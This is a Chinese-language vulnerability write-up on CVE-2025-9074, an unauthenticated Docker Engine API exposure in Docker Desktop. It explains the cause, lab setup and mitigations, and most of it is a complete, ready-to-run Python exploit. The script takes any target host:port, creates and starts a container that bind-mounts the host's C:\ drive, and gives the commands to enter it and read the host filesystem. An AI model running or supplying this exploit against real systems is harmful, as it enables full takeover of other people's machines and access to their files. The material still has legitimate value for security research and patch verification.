> POC 仅用于学习研究，请勿用于非法用途！！！
# 漏洞简介
#### 基本信息
|项目	|内容	|
|-----------|-----------|
|漏洞编号	|CVE-2025-9074	|
|漏洞名称	|DockerDesktop未授权访问漏洞	|
|公开时间	|2025年8月20日	|
|CVSS3.1评分	|9.3（严重/Critical）	|
|影响范围	|Windows、macOS平台的DockerDesktop	|
|漏洞类型	|容器逃逸/未授权访问/SSRF	|
#### 漏洞概述
CVE-2025-9074是DockerDesktop中存在的一个高危容器逃逸漏洞，攻击者利用该漏洞，可以在无需任何认证的情况下，创建并启动具有主机文件系统挂载权限的特权容器，最终实现对宿主机的完全控制。  

#### 受影响版本
受影响版本：DockerDesktop V4.44.3之前的所有版本  

#### 不同平台影响差异
|平台	|影响程度	|说明	|
|-----------|-----------|-----------|	
|Windows	|🔴严重	|可完全控制宿主机，以管理员权限挂载整个文件系统，可覆盖系统DLL提权	|
|macOS	|🟡中等	|隔离性较好，尝试挂载用户目录时会提示授权，但仍可控制Docker应用和容器，植入后门	|
|Linux	|🟢不受影响	|Linux版使用命名管道（NamedPipe）而非TCPsocket通信	|


# 漏洞原理分析
DockerDesktop为了在宿主机和容器之间提供网络通信，在内部创建了一个私有网络子网，DockerEngineAPI监听在该子网的2375端口。  
由于网络配置的疏忽，宿主机局域网内其它设备或者宿主机运行的其它容器都可能在无任何身份验证的情况下访问该API接口，当攻击者利用该API接口创建并启动具有主机文件系统挂载权限的特权容器后，即可通过特权容器来控制宿主机。  

# 靶场搭建
#### 安装DockerDesktop程序
DockerDesktop V4.44.3程序官方下载链接（Win64）：https://desktop.docker.com/win/main/amd64/202017/Docker%20Desktop%20Installer.exe?utm_source=docker&utm_medium=webreferral&utm_campaign=docs-driven-download-windows
#### 暴露DockerEngineAPI接口
![alt](url)

# 漏洞复现
#### 环境
Python3
#### POC
```python
import requests
import json
import sys


DEFAULT_HOST = "127.0.0.1"
DEFAULT_PORT = "2375"
# 墙内可替换为网络环境更稳定的镜像
IMAGE_NAME = "swr.cn-north-4.myhuaweicloud.com/ddn-k8s/quay.io/devtron/nats:2.9.3-alpine"


def check_and_exploit_docker_api(target_host):
    """
    Executes the PoC steps targeting an unauthenticated Docker API.
    """
    target_url = f"http://{target_host}"

    print(f"[+] Target URL: {target_url}")

    print("[1/5] Checking Docker API connection status...")
    info_url = f"{target_url}/info"

    try:
        response = requests.get(info_url, timeout=10)
        response.raise_for_status()

        if 'ServerVersion' in response.text and response.status_code == 200:
            print("[+] Connection successful! Docker API exposure detected.")
            # Required message for successful initial check
            print("Detected presence of CVE-2025-9074 vulnerability.")
        else:
            print("[-] API is reachable, but the response content does not look like the Docker Engine API.")
            return

    except requests.exceptions.RequestException as e:
        print(f"[-] Connection failed or API is not exposed/accessible. Error: {e}")
        sys.exit(1)

    print(f"\n[2/5] Attempting to pull the required image: {IMAGE_NAME}...")
    pull_url = f"{target_url}/images/create?fromImage={IMAGE_NAME}&tag=latest"

    try:
        response = requests.post(pull_url, timeout=30)
        response.raise_for_status()

        if '{"status":"Pull complete"}' in response.text or '{"status":"Image is up to date' in response.text:
            print(f"[+] Image '{IMAGE_NAME}' pulled or already present successfully.")
        else:
            print(f"[?] Image pull request sent successfully. Daemon should have the image now.")

    except requests.exceptions.RequestException as e:
        print(f"[-] Image pull failed. This might cause the next step to fail. Error: {e}")
        pass

    print("\n[3/5] Preparing malicious container creation request payload...")
    payload = {
        "Image": IMAGE_NAME,
        "Cmd": ["/bin/sh"],
        "Tty": True,
        "HostConfig": {
            "Mounts": [
                {
                    "Type": "bind",
                    # Source目录需要根据目标文件系统来调整
                    "Source": "C:\\",
                    "Target": "/mnt"
                }
            ]
        }
    }

    print("[4/5] Sending container creation request...")
    create_url = f"{target_url}/containers/create"

    try:
        response = requests.post(create_url, json=payload, timeout=10)
        response.raise_for_status()

        container_data = response.json()
        container_id = container_data.get('Id')

        if not container_id:
            print(f"[-] Container creation failed; no ID received. Response: {response.text}")
            return

        short_id = container_id[:12]
        print(f"[+] Container created successfully. ID: {short_id}")

        print("[5/5] Starting container...")
        start_url = f"{target_url}/containers/{container_id}/start"

        response = requests.post(start_url, timeout=5)
        response.raise_for_status()

        print("[+] Container started successfully!")

        print("\n==============================================")
        print(
            "[*] PoC completed. You can now manually connect to the newly created container to access the host's filesystem:")
        print(f"    docker exec -it {short_id} sh")
        print("[*] Inside the container, the host's bind-mounted path will be located at /mnt.")
        print("    Example: Type 'ls /mnt' to view the host directory.")
        print("==============================================")


    except requests.exceptions.RequestException as e:
        print(f"[-] An error occurred during the execution of the exploit step: {e}")
        if 'response' in locals() and response.status_code == 404:
            print("[!!!] Check: The image might still not be available on the daemon.")
    except json.JSONDecodeError:
        print("[-] Received invalid JSON response.")


if __name__ == '__main__':
    default_target = f"{DEFAULT_HOST}:{DEFAULT_PORT}"

    if len(sys.argv) > 1:
        target_host = sys.argv[1]
    else:
        target_host = input(f"Please enter the host:port of the target Docker API (Default: {default_target}): ")
        if not target_host:
            target_host = default_target

    check_and_exploit_docker_api(target_host)
```

#### 复现过程截图
成功创建特权容器
![alt](url)
进入特权容器执行命令
![alt](url)
# 漏洞加固方式
#### 官方推荐
升级DockerDesktop至安全版本  
升级目标：DockerDesktop>V4.44.3  
#### 临时方案
禁用“Expose daemon on tcp://localhost:2375 without TLS”